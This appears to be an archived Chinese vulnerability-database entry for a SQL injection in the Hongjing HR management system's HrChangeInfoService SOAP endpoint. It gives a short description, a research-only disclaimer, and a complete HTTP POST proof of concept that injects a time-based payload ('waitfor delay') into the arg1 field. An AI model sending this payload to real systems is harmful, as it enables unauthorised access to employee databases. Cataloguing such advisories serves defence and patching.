---
title: 宏景人力资源管理系统 HrChangeInfoService SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 宏景
product: 宏景人力资源管理系统
published: '2025-06-12'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/9baed4fd-9be6-4680-a509-c49daa4788e5
biupoc_url: https://poc.biu.life/ti/Bb8a7xw5qWJs_JpxE_RvvrMPDf_D0xu3FD7fIh3G7xHjKLbjopvqNU8hZnjnkKJq0T213Wlig0dEMQ2qoA4HfE6W9U361ZXduOlUCsrS6McKTGL89I3yAceopnUd
references:
- https://ddpoc.com/DVB-2025-9335.html
- https://www.ddpoc.com/DVB-2025-9335.html
- https://github.com/Mr-xn/Penetration_Testing_POC
- https://cn-sec.com/archives/tag/%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E/page/20
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://mrxn.net/author/1/page/16
- https://www.ddpoc.com/DVB-2024-7178.html
- https://ddpoc.com/DVB-2024-7812.html
---

# 宏景人力资源管理系统 HrChangeInfoService SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Bb8a7xw5qWJs_JpxE_RvvrMPDf_D0xu3FD7fIh3G7xHjKLbjopvqNU8hZnjnkKJq0T213Wlig0dEMQ2qoA4HfE6W9U361ZXduOlUCsrS6McKTGL89I3yAceopnUd) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：宏景人力资源管理系统
- **收录日期**：2025-06-12
- **PoC 状态**：Public

## 描述

SQL注入漏洞是指攻击者通过在Web应用程序的输入字段中插入恶意SQL代码，从而绕过应用程序的安全措施，直接对数据库执行非法操作。这种漏洞通常发生在应用程序未对用户输入进行充分验证和过滤的情况下，使得攻击者能够获取、修改或删除数据库中的数据，甚至可能执行服务器上的任意代码。

## PoC

```http
POST /services/HrChangeInfoService HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36
Accept-Encoding: gzip, deflate
Accept: */*
Connection: keep-alive
Content-Type: application/xml; charset=utf-8
Content-Length: 378

<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" 
                  xmlns:hr="http://www.hjsj.com/HrChangeInfoService">
   <soapenv:Header/>
   <soapenv:Body>
      <hr:getChangeUsers>
         <arg0>
</arg0>
         <arg1>admin';waitfor delay '0:0:5'--</arg1>
         <arg2>1</arg2>
      </hr:getChangeUsers>
   </soapenv:Body>
</soapenv:Envelope>
```

独立文件：[`pocs/2025/2025_宏景人力资源管理系统-hrchangeinfoservice-sql注入漏洞.http`](../../pocs/2025/2025_宏景人力资源管理系统-hrchangeinfoservice-sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/9baed4fd-9be6-4680-a509-c49daa4788e5
- https://ddpoc.com/DVB-2025-9335.html
- https://www.ddpoc.com/DVB-2025-9335.html
- https://github.com/Mr-xn/Penetration_Testing_POC
- https://cn-sec.com/archives/tag/%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E/page/20
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://mrxn.net/author/1/page/16
- https://www.ddpoc.com/DVB-2024-7178.html
- https://ddpoc.com/DVB-2024-7812.html
